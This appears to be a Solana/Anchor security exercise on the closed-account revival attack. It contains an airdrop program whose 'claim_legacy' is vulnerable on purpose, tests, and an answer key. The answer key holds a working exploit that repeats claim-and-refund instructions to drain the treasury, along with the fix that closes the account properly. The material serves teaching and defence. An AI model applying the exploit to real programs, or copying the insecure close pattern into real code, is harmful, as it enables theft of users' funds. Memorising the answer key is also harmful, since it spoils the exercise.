# Problem 1316: Closed Account Revival

- **Difficulty:** Hard
- **Topics:** Anchor, closing accounts, revival attack, `AccountsClose`, same-transaction instruction sequences, rent-exempt minimum, exploit then fix, LiteSVM
- **Source:** Original. Read [`AccountsClose`](https://docs.rs/anchor-lang/1.2.2/anchor_lang/trait.AccountsClose.html)
  and [Anchor: account constraints (`close`)](https://www.anchor-lang.com/docs/references/account-constraints).

## Real-world context

**From security reviews:** The Crytic solana-lints project (Sealevel Attacks) collects lints for
classic Solana mistakes, among them insecure closing of accounts, arbitrary CPI, and owner,
signer, sysvar and type cosplay checks
([crytic/solana-lints (Sealevel Attacks)](https://github.com/crytic/solana-lints)).

The runtime deletes an account that ends a transaction with zero lamports, but not before: until
the transaction ends, a later instruction still sees the account with its old data, and anyone can
send it lamports so that it survives. Closing an account is therefore a review checklist item in
every program that pays out against a record, and exploit write-ups for it are short instruction
sequences like the one you write here.

## Problem

An airdrop program pays eligible users out of a treasury:

- `Pool { admin, bump }` is a PDA with seeds `[b"pool"]`. Its lamports above its rent-exempt
  minimum are the treasury; anyone may top it up with a plain transfer.
- `Allocation { owner, amount, bump }` is a PDA with seeds `[b"allocation", owner]`, created by the
  admin with `create_allocation(owner, amount)`. The admin pays its rent.
- `claim_legacy()` (given, **vulnerable**) and `claim()` (the version you fix): the `owner` signs, the
  pool pays `allocation.amount` lamports to the owner (`ClaimError::PoolUnderfunded` (6000) when
  that would take the pool below its rent-exempt minimum), and then the allocation is "closed" so
  that it can be claimed only once. In `claim_legacy` the closing is the helper `drain`, which moves
  all lamports of the allocation to the owner and does nothing else. The rent of the allocation goes
  back to the owner too.

The tests run real transactions in
[LiteSVM](https://docs.rs/litesvm/0.18.4/litesvm/struct.LiteSVM.html) against your compiled program.

**Part 1, exploit.** Write `exploit(target, view)`. It returns the instructions of one transaction
that the attacker signs. The attacker owns one allocation (`view.amount` lamports) and wants the
pool to pay it out as many times as the treasury allows: `view.pool_spare` is the number of
lamports the pool holds above its rent-exempt minimum, and `view.allocation_rent` is the
rent-exempt minimum of an allocation account. Part 1 runs against `Target::Legacy`; the helpers
`claim_ix` and `allocation_address` are given. The attacker may not be paid more than the
pool holds, and a claim that the pool cannot pay rolls the whole transaction back.

**Part 2, fix.** Fix `claim` so that the same exploit sent to `Target::Current` fails with
`AccountOwnedByWrongProgram` (3007) or `AccountDiscriminatorMismatch` (3002) (the revived account
is no longer an `Allocation`), moves no lamports, and so that an honest claim still pays exactly
once and refunds the rent. Leave `claim_legacy` as it is.

## Examples

```text
rent of an allocation account = R
pool spare = 5_500_000, the attacker's allocation = 1_000_000

exploit(Legacy, view), sent as one transaction -> ok
    the attacker gains 5_000_000 + R lamports (five payouts of the same allocation)
    the pool keeps 500_000 spare lamports: it could not pay a sixth time
    a later claim of another user's allocation of 1_000_000 -> PoolUnderfunded (6000)

pool spare = 1_500_000, allocation = 1_000_000 -> one payout (a second would not fit)

exploit(Current, view) after the fix -> error 3007 or 3002, the whole transaction rolls back
an honest claim(), then a second claim() in a later transaction -> AccountNotInitialized (3012)
```

## Constraints

- Part 1: use only the `claim_legacy` instruction and ordinary system transfers; do not edit
  `claim_legacy`, `drain`, `pay_out` or the tests.
- Part 2: change only the closing in `claim` (and, if you choose the `close` constraint, the
  `Claim` accounts struct).

## Hints

1. After `claim_legacy`, what is left of the allocation account, and what keeps the runtime from
   deleting it before the next instruction runs?
2. `anchor_lang::solana_program::system_instruction::transfer(&from, &to, lamports)` sends lamports to
   any account, including a program-owned one that was just drained.
3. Anchor's `AccountsClose::close` (the `close` constraint) credits the destination, sets the
   lamports to 0, assigns the account to the System Program and resizes it to zero bytes.
   A revived account is then an empty System account, not an `Allocation`.

## Starter code

Write your code in [`anchor/practice/p1316_closed_account_revival/src/lib.rs`](../anchor/practice/p1316_closed_account_revival/src/lib.rs) (replace every `todo!(...)`, keep the tests unchanged), then build the program and run its tests:

```bash
cd anchor
cargo build-sbf --manifest-path practice/p1316_closed_account_revival/Cargo.toml
cargo test -p p1316_closed_account_revival_practice
```

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{InstructionData, ToAccountMetas};

declare_id!("CQS45jg2MqUmdn2YFNdnPid6L7nVegw8UiYaxhbtjFrb");

pub const POOL_SEED: &[u8] = b"pool";
pub const ALLOCATION_SEED: &[u8] = b"allocation";

#[program]
pub mod p1316_closed_account_revival {
    use super::*;

    pub fn init_pool(ctx: Context<InitPool>) -> Result<()> {
        ctx.accounts.pool.set_inner(Pool {
            admin: ctx.accounts.admin.key(),
            bump: ctx.bumps.pool,
        });
        Ok(())
    }

    pub fn create_allocation(
        ctx: Context<CreateAllocation>,
        owner: Pubkey,
        amount: u64,
    ) -> Result<()> {
        ctx.accounts.allocation.set_inner(Allocation {
            owner,
            amount,
            bump: ctx.bumps.allocation,
        });
        Ok(())
    }

    /// The deployed version. Vulnerable: do not edit.
    pub fn claim_legacy(ctx: Context<ClaimLegacy>) -> Result<()> {
        pay_out(
            &ctx.accounts.pool,
            &ctx.accounts.allocation,
            &ctx.accounts.owner,
        )?;
        drain(
            &ctx.accounts.allocation.to_account_info(),
            &ctx.accounts.owner.to_account_info(),
        )
    }

    /// The successor of `claim_legacy`: fix its closing.
    pub fn claim(ctx: Context<Claim>) -> Result<()> {
        pay_out(
            &ctx.accounts.pool,
            &ctx.accounts.allocation,
            &ctx.accounts.owner,
        )?;
        drain(
            &ctx.accounts.allocation.to_account_info(),
            &ctx.accounts.owner.to_account_info(),
        )
    }
}

/// Moves `allocation.amount` lamports from the pool to `owner`, keeping the pool rent-exempt.
fn pay_out<'info>(
    pool: &Account<'info, Pool>,
    allocation: &Account<'info, Allocation>,
    owner: &Signer<'info>,
) -> Result<()> {
    let pool_info = pool.to_account_info();
    let owner_info = owner.to_account_info();
    let minimum = Rent::get()?.minimum_balance(pool_info.data_len());
    let remaining = pool_info
        .lamports()
        .checked_sub(allocation.amount)
        .filter(|remaining| *remaining >= minimum)
        .ok_or(ClaimError::PoolUnderfunded)?;
    let credited = owner_info
        .lamports()
        .checked_add(allocation.amount)
        .ok_or(ClaimError::Overflow)?;
    **pool_info.try_borrow_mut_lamports()? = remaining;
    **owner_info.try_borrow_mut_lamports()? = credited;
    Ok(())
}

/// "Closes" an account by moving every lamport of `info` to `destination`. Nothing else changes.
fn drain<'info>(info: &AccountInfo<'info>, destination: &AccountInfo<'info>) -> Result<()> {
    let credited = destination
        .lamports()
        .checked_add(info.lamports())
        .ok_or(ClaimError::Overflow)?;
    **destination.try_borrow_mut_lamports()? = credited;
    **info.try_borrow_mut_lamports()? = 0;
    Ok(())
}

#[derive(Accounts)]
pub struct InitPool<'info> {
    #[account(init, payer = admin, space = 8 + Pool::INIT_SPACE, seeds = [POOL_SEED], bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(owner: Pubkey)]
pub struct CreateAllocation<'info> {
    #[account(seeds = [POOL_SEED], bump = pool.bump, has_one = admin)]
    pub pool: Account<'info, Pool>,
    #[account(
        init,
        payer = admin,
        space = 8 + Allocation::INIT_SPACE,
        seeds = [ALLOCATION_SEED, owner.as_ref()],
        bump
    )]
    pub allocation: Account<'info, Allocation>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct ClaimLegacy<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(
        mut,
        seeds = [ALLOCATION_SEED, owner.key().as_ref()],
        bump = allocation.bump,
        has_one = owner
    )]
    pub allocation: Account<'info, Allocation>,
    #[account(mut)]
    pub owner: Signer<'info>,
}

#[derive(Accounts)]
pub struct Claim<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(
        mut,
        seeds = [ALLOCATION_SEED, owner.key().as_ref()],
        bump = allocation.bump,
        has_one = owner
    )]
    pub allocation: Account<'info, Allocation>,
    #[account(mut)]
    pub owner: Signer<'info>,
}

#[account]
#[derive(InitSpace)]
pub struct Pool {
    pub admin: Pubkey,
    pub bump: u8,
}

#[account]
#[derive(InitSpace)]
pub struct Allocation {
    pub owner: Pubkey,
    /// Lamports the pool pays when the owner claims.
    pub amount: u64,
    pub bump: u8,
}

#[error_code]
pub enum ClaimError {
    #[msg("the pool cannot pay this claim and stay rent-exempt")]
    PoolUnderfunded,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// Which claim instruction a transaction goes to.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Target {
    /// `claim_legacy`, the deployed version.
    Legacy,
    /// `claim`, the version you fix.
    Current,
}

/// What an attacker can read from the chain before attacking.
#[derive(Clone, Copy, Debug)]
pub struct AttackView {
    /// The attacker's wallet. It owns an allocation and signs the attack transaction.
    pub attacker: Pubkey,
    /// Lamports of the attacker's allocation.
    pub amount: u64,
    /// The rent-exempt minimum of an allocation account.
    pub allocation_rent: u64,
    /// Lamports of the pool above its own rent-exempt minimum.
    pub pool_spare: u64,
}

pub fn pool_address() -> Pubkey {
    Pubkey::find_program_address(&[POOL_SEED], &ID).0
}

pub fn allocation_address(owner: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[ALLOCATION_SEED, owner.as_ref()], &ID).0
}

pub fn init_pool_ix(admin: Pubkey) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::InitPool {
            pool: pool_address(),
            admin,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::InitPool {}.data(),
    }
}

pub fn create_allocation_ix(admin: Pubkey, owner: Pubkey, amount: u64) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::CreateAllocation {
            pool: pool_address(),
            allocation: allocation_address(&owner),
            admin,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::CreateAllocation { owner, amount }.data(),
    }
}

/// `owner` claims their allocation through the instruction that `target` names.
pub fn claim_ix(target: Target, owner: Pubkey) -> Instruction {
    let pool = pool_address();
    let allocation = allocation_address(&owner);
    match target {
        Target::Legacy => Instruction {
            program_id: ID,
            accounts: accounts::ClaimLegacy {
                pool,
                allocation,
                owner,
            }
            .to_account_metas(None),
            data: instruction::ClaimLegacy {}.data(),
        },
        Target::Current => Instruction {
            program_id: ID,
            accounts: accounts::Claim {
                pool,
                allocation,
                owner,
            }
            .to_account_metas(None),
            data: instruction::Claim {}.data(),
        },
    }
}

/// Part 1. The instructions of one transaction, signed by `view.attacker`, that make the pool pay
/// the attacker's allocation as many times as its spare lamports allow.
pub fn exploit(target: Target, view: &AttackView) -> Vec<Instruction> {
    todo!("Write your solution here")
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```rust
#[cfg(test)]
mod tests {
    use super::*;
    use anchor_lang::AccountDeserialize;
    use test_utils::*;

    const ALLOCATION: u64 = 1_000_000;

    struct Fixture {
        svm: LiteSVM,
        payer: Keypair,
        admin: Keypair,
    }

    fn fixture(pool_spare: u64) -> Fixture {
        let (mut svm, payer) = test_utils::setup!(ID);
        let admin = funded_keypair(&mut svm, 10_000_000_000);
        send(&mut svm, &payer, &[init_pool_ix(admin.pubkey())], &[&admin]).expect("init_pool");
        let top_up = anchor_lang::solana_program::system_instruction::transfer(
            &payer.pubkey(),
            &pool_address(),
            pool_spare,
        );
        send(&mut svm, &payer, &[top_up], &[]).expect("fund the pool");
        Fixture { svm, payer, admin }
    }

    /// A user with an allocation of `amount` lamports and a wallet that holds 1 SOL.
    fn user_with_allocation(f: &mut Fixture, amount: u64) -> Keypair {
        let user = funded_keypair(&mut f.svm, 1_000_000_000);
        let ix = create_allocation_ix(f.admin.pubkey(), user.pubkey(), amount);
        send(&mut f.svm, &f.payer, &[ix], &[&f.admin]).expect("create_allocation");
        user
    }

    fn lamports(f: &Fixture, address: Pubkey) -> u64 {
        f.svm.get_balance(&address).unwrap_or(0)
    }

    fn allocation_rent(f: &Fixture) -> u64 {
        f.svm
            .minimum_balance_for_rent_exemption(8 + Allocation::INIT_SPACE)
    }

    fn pool_spare(f: &Fixture) -> u64 {
        let minimum = f
            .svm
            .minimum_balance_for_rent_exemption(8 + Pool::INIT_SPACE);
        lamports(f, pool_address()) - minimum
    }

    fn view_of(f: &Fixture, attacker: &Keypair, amount: u64) -> AttackView {
        AttackView {
            attacker: attacker.pubkey(),
            amount,
            allocation_rent: allocation_rent(f),
            pool_spare: pool_spare(f),
        }
    }

    fn run_exploit(f: &mut Fixture, target: Target, attacker: &Keypair) -> TransactionResult {
        let ixs = exploit(target, &view_of(f, attacker, ALLOCATION));
        send(&mut f.svm, &f.payer, &ixs, &[attacker])
    }

    fn claim(f: &mut Fixture, target: Target, owner: &Keypair) -> TransactionResult {
        send(
            &mut f.svm,
            &f.payer,
            &[claim_ix(target, owner.pubkey())],
            &[owner],
        )
    }

    fn rejected_as_revival(result: &TransactionResult) -> bool {
        let wrong_owner = anchor_lang::error::ErrorCode::AccountOwnedByWrongProgram as u32;
        let mismatch = anchor_lang::error::ErrorCode::AccountDiscriminatorMismatch as u32;
        matches!(custom_error(result), Some(code) if code == wrong_owner || code == mismatch)
    }

    #[test]
    fn exploit_pays_the_same_allocation_five_times() {
        let mut f = fixture(5_500_000);
        let attacker = user_with_allocation(&mut f, ALLOCATION);
        let bob = user_with_allocation(&mut f, ALLOCATION);
        let before = lamports(&f, attacker.pubkey());
        let rent = allocation_rent(&f);
        run_exploit(&mut f, Target::Legacy, &attacker).expect("the exploit succeeds");
        assert_eq!(
            lamports(&f, attacker.pubkey()),
            before + 5 * ALLOCATION + rent,
            "five payouts plus the rent that an honest claim also refunds"
        );
        assert_eq!(pool_spare(&f), 500_000, "a sixth payout would not fit");
        assert!(f
            .svm
            .get_account(&allocation_address(&attacker.pubkey()))
            .is_none());
        let result = claim(&mut f, Target::Legacy, &bob);
        assert_eq!(
            custom_error(&result),
            Some(u32::from(ClaimError::PoolUnderfunded)),
            "Bob's allocation is no longer backed"
        );
    }

    #[test]
    fn exploit_uses_every_payout_the_pool_can_afford_and_no_more() {
        for (spare, payouts) in [(1_500_000u64, 1u64), (2_000_000, 2), (7_999_999, 7)] {
            let mut f = fixture(spare);
            let attacker = user_with_allocation(&mut f, ALLOCATION);
            let before = lamports(&f, attacker.pubkey());
            let rent = allocation_rent(&f);
            run_exploit(&mut f, Target::Legacy, &attacker).expect("the exploit succeeds");
            assert_eq!(
                lamports(&f, attacker.pubkey()),
                before + payouts * ALLOCATION + rent,
                "pool spare {spare}"
            );
            assert_eq!(pool_spare(&f), spare - payouts * ALLOCATION);
        }
    }

    #[test]
    fn current_claim_rejects_the_revived_allocation() {
        let mut f = fixture(5_500_000);
        let attacker = user_with_allocation(&mut f, ALLOCATION);
        let spare = pool_spare(&f);
        let before = lamports(&f, attacker.pubkey());
        let result = run_exploit(&mut f, Target::Current, &attacker);
        assert!(
            rejected_as_revival(&result),
            "expected AccountOwnedByWrongProgram (3007) or AccountDiscriminatorMismatch (3002), got {:?}",
            instruction_error(&result)
        );
        assert_eq!(pool_spare(&f), spare, "no lamport left the pool");
        assert_eq!(lamports(&f, attacker.pubkey()), before);
        assert!(f
            .svm
            .get_account(&allocation_address(&attacker.pubkey()))
            .is_some());
    }

    #[test]
    fn current_claim_closes_the_account_and_pays_exactly_once() {
        let mut f = fixture(5_500_000);
        let attacker = user_with_allocation(&mut f, ALLOCATION);
        let bob = user_with_allocation(&mut f, ALLOCATION);
        let result = run_exploit(&mut f, Target::Current, &attacker);
        assert!(
            rejected_as_revival(&result),
            "the attack must fail first, got {:?}",
            instruction_error(&result)
        );
        let rent = allocation_rent(&f);
        let before = lamports(&f, attacker.pubkey());
        claim(&mut f, Target::Current, &attacker).expect("an honest claim");
        assert_eq!(lamports(&f, attacker.pubkey()), before + ALLOCATION + rent);
        assert!(f
            .svm
            .get_account(&allocation_address(&attacker.pubkey()))
            .is_none());
        let again = claim(&mut f, Target::Current, &attacker);
        assert_eq!(
            custom_error(&again),
            Some(anchor_lang::error::ErrorCode::AccountNotInitialized as u32)
        );
        claim(&mut f, Target::Current, &bob).expect("another user's claim still works");
        assert_eq!(pool_spare(&f), 5_500_000 - 2 * ALLOCATION);
    }

    #[test]
    fn current_claim_leaves_nothing_to_revive_across_transactions() {
        let mut f = fixture(5_500_000);
        let attacker = user_with_allocation(&mut f, ALLOCATION);
        let allocation = allocation_address(&attacker.pubkey());
        let rent = allocation_rent(&f);
        let refund = anchor_lang::solana_program::system_instruction::transfer(
            &attacker.pubkey(),
            &allocation,
            rent,
        );
        let ixs = [claim_ix(Target::Current, attacker.pubkey()), refund];
        send(&mut f.svm, &f.payer, &ixs, &[&attacker]).expect("claim and refund");
        let revived = f
            .svm
            .get_account(&allocation)
            .expect("the refund keeps the address alive");
        assert_eq!(revived.lamports, rent);
        assert!(
            Allocation::try_deserialize(&mut revived.data.as_slice()).is_err(),
            "a revived account must not decode as an Allocation"
        );
        let result = claim(&mut f, Target::Current, &attacker);
        assert!(
            rejected_as_revival(&result),
            "expected 3007 or 3002, got {:?}",
            instruction_error(&result)
        );
        assert_eq!(pool_spare(&f), 5_500_000 - ALLOCATION, "paid exactly once");
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** `drain` moves the lamports and leaves the owner (this program) and the data
(discriminator, `owner`, `amount`) untouched. The account is "closed" only in the sense that it
holds no lamports, and the runtime removes such an account only at the end of the transaction. If
the attacker sends the rent back right after the claim, the account is a valid `Allocation` again,
and the next `claim_legacy` in the same transaction pays it again, and the closing refunds the
rent that the attacker is about to send once more. The sequence is
`claim, refund R, claim, refund R, ..., claim` with `floor(pool_spare / amount)` claims; the
last one really closes the account. The net cost of each revival is zero, because the refund of
one claim pays for the revival that follows it.

The fix is to close the account the way Anchor does it: `AccountsClose::close` (or `close =
owner`) moves the lamports, assigns the account to the System Program and shrinks its data to zero
bytes. A revived account is then an empty System account, so `Account<Allocation>` rejects it
with `AccountOwnedByWrongProgram`. Zeroing the data and writing a closed marker by hand also works
(the zeroed discriminator no longer matches, `AccountDiscriminatorMismatch`), but the built-in way
leaves less to get wrong.

**Rust concepts:** `AccountInfo` lamport borrows (`try_borrow_mut_lamports`), `AccountsClose`,
building a `Vec<Instruction>` in a loop, integer division for the number of repetitions, the
System Program `transfer` instruction.

```rust
use anchor_lang::prelude::*;
use anchor_lang::solana_program::instruction::Instruction;
use anchor_lang::{InstructionData, ToAccountMetas};

declare_id!("CQS45jg2MqUmdn2YFNdnPid6L7nVegw8UiYaxhbtjFrb");

pub const POOL_SEED: &[u8] = b"pool";
pub const ALLOCATION_SEED: &[u8] = b"allocation";

#[program]
pub mod p1316_closed_account_revival {
    use super::*;

    pub fn init_pool(ctx: Context<InitPool>) -> Result<()> {
        ctx.accounts.pool.set_inner(Pool {
            admin: ctx.accounts.admin.key(),
            bump: ctx.bumps.pool,
        });
        Ok(())
    }

    pub fn create_allocation(
        ctx: Context<CreateAllocation>,
        owner: Pubkey,
        amount: u64,
    ) -> Result<()> {
        ctx.accounts.allocation.set_inner(Allocation {
            owner,
            amount,
            bump: ctx.bumps.allocation,
        });
        Ok(())
    }

    /// The deployed version. Vulnerable: do not edit.
    pub fn claim_legacy(ctx: Context<ClaimLegacy>) -> Result<()> {
        pay_out(
            &ctx.accounts.pool,
            &ctx.accounts.allocation,
            &ctx.accounts.owner,
        )?;
        drain(
            &ctx.accounts.allocation.to_account_info(),
            &ctx.accounts.owner.to_account_info(),
        )
    }

    /// The successor of `claim_legacy`: fix its closing.
    pub fn claim(ctx: Context<Claim>) -> Result<()> {
        pay_out(
            &ctx.accounts.pool,
            &ctx.accounts.allocation,
            &ctx.accounts.owner,
        )?;
        ctx.accounts
            .allocation
            .close(ctx.accounts.owner.to_account_info())
    }
}

/// Moves `allocation.amount` lamports from the pool to `owner`, keeping the pool rent-exempt.
fn pay_out<'info>(
    pool: &Account<'info, Pool>,
    allocation: &Account<'info, Allocation>,
    owner: &Signer<'info>,
) -> Result<()> {
    let pool_info = pool.to_account_info();
    let owner_info = owner.to_account_info();
    let minimum = Rent::get()?.minimum_balance(pool_info.data_len());
    let remaining = pool_info
        .lamports()
        .checked_sub(allocation.amount)
        .filter(|remaining| *remaining >= minimum)
        .ok_or(ClaimError::PoolUnderfunded)?;
    let credited = owner_info
        .lamports()
        .checked_add(allocation.amount)
        .ok_or(ClaimError::Overflow)?;
    **pool_info.try_borrow_mut_lamports()? = remaining;
    **owner_info.try_borrow_mut_lamports()? = credited;
    Ok(())
}

/// "Closes" an account by moving every lamport of `info` to `destination`. Nothing else changes.
fn drain<'info>(info: &AccountInfo<'info>, destination: &AccountInfo<'info>) -> Result<()> {
    let credited = destination
        .lamports()
        .checked_add(info.lamports())
        .ok_or(ClaimError::Overflow)?;
    **destination.try_borrow_mut_lamports()? = credited;
    **info.try_borrow_mut_lamports()? = 0;
    Ok(())
}

#[derive(Accounts)]
pub struct InitPool<'info> {
    #[account(init, payer = admin, space = 8 + Pool::INIT_SPACE, seeds = [POOL_SEED], bump)]
    pub pool: Account<'info, Pool>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
#[instruction(owner: Pubkey)]
pub struct CreateAllocation<'info> {
    #[account(seeds = [POOL_SEED], bump = pool.bump, has_one = admin)]
    pub pool: Account<'info, Pool>,
    #[account(
        init,
        payer = admin,
        space = 8 + Allocation::INIT_SPACE,
        seeds = [ALLOCATION_SEED, owner.as_ref()],
        bump
    )]
    pub allocation: Account<'info, Allocation>,
    #[account(mut)]
    pub admin: Signer<'info>,
    pub system_program: Program<'info, System>,
}

#[derive(Accounts)]
pub struct ClaimLegacy<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(
        mut,
        seeds = [ALLOCATION_SEED, owner.key().as_ref()],
        bump = allocation.bump,
        has_one = owner
    )]
    pub allocation: Account<'info, Allocation>,
    #[account(mut)]
    pub owner: Signer<'info>,
}

#[derive(Accounts)]
pub struct Claim<'info> {
    #[account(mut, seeds = [POOL_SEED], bump = pool.bump)]
    pub pool: Account<'info, Pool>,
    #[account(
        mut,
        seeds = [ALLOCATION_SEED, owner.key().as_ref()],
        bump = allocation.bump,
        has_one = owner
    )]
    pub allocation: Account<'info, Allocation>,
    #[account(mut)]
    pub owner: Signer<'info>,
}

#[account]
#[derive(InitSpace)]
pub struct Pool {
    pub admin: Pubkey,
    pub bump: u8,
}

#[account]
#[derive(InitSpace)]
pub struct Allocation {
    pub owner: Pubkey,
    /// Lamports the pool pays when the owner claims.
    pub amount: u64,
    pub bump: u8,
}

#[error_code]
pub enum ClaimError {
    #[msg("the pool cannot pay this claim and stay rent-exempt")]
    PoolUnderfunded,
    #[msg("arithmetic overflow")]
    Overflow,
}

/// Which claim instruction a transaction goes to.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub enum Target {
    /// `claim_legacy`, the deployed version.
    Legacy,
    /// `claim`, the version you fix.
    Current,
}

/// What an attacker can read from the chain before attacking.
#[derive(Clone, Copy, Debug)]
pub struct AttackView {
    /// The attacker's wallet. It owns an allocation and signs the attack transaction.
    pub attacker: Pubkey,
    /// Lamports of the attacker's allocation.
    pub amount: u64,
    /// The rent-exempt minimum of an allocation account.
    pub allocation_rent: u64,
    /// Lamports of the pool above its own rent-exempt minimum.
    pub pool_spare: u64,
}

pub fn pool_address() -> Pubkey {
    Pubkey::find_program_address(&[POOL_SEED], &ID).0
}

pub fn allocation_address(owner: &Pubkey) -> Pubkey {
    Pubkey::find_program_address(&[ALLOCATION_SEED, owner.as_ref()], &ID).0
}

pub fn init_pool_ix(admin: Pubkey) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::InitPool {
            pool: pool_address(),
            admin,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::InitPool {}.data(),
    }
}

pub fn create_allocation_ix(admin: Pubkey, owner: Pubkey, amount: u64) -> Instruction {
    Instruction {
        program_id: ID,
        accounts: accounts::CreateAllocation {
            pool: pool_address(),
            allocation: allocation_address(&owner),
            admin,
            system_program: anchor_lang::system_program::ID,
        }
        .to_account_metas(None),
        data: instruction::CreateAllocation { owner, amount }.data(),
    }
}

/// `owner` claims their allocation through the instruction that `target` names.
pub fn claim_ix(target: Target, owner: Pubkey) -> Instruction {
    let pool = pool_address();
    let allocation = allocation_address(&owner);
    match target {
        Target::Legacy => Instruction {
            program_id: ID,
            accounts: accounts::ClaimLegacy {
                pool,
                allocation,
                owner,
            }
            .to_account_metas(None),
            data: instruction::ClaimLegacy {}.data(),
        },
        Target::Current => Instruction {
            program_id: ID,
            accounts: accounts::Claim {
                pool,
                allocation,
                owner,
            }
            .to_account_metas(None),
            data: instruction::Claim {}.data(),
        },
    }
}

/// Part 1. The instructions of one transaction, signed by `view.attacker`, that make the pool pay
/// the attacker's allocation as many times as its spare lamports allow.
pub fn exploit(target: Target, view: &AttackView) -> Vec<Instruction> {
    let allocation = allocation_address(&view.attacker);
    let payouts = view.pool_spare / view.amount;
    let mut instructions = Vec::new();
    for i in 0..payouts {
        if i > 0 {
            instructions.push(anchor_lang::solana_program::system_instruction::transfer(
                &view.attacker,
                &allocation,
                view.allocation_rent,
            ));
        }
        instructions.push(claim_ix(target, view.attacker));
    }
    instructions
}
```

Full tested solution: [`anchor/solutions/p1316_closed_account_revival/src/lib.rs`](../anchor/solutions/p1316_closed_account_revival/src/lib.rs)

</details>
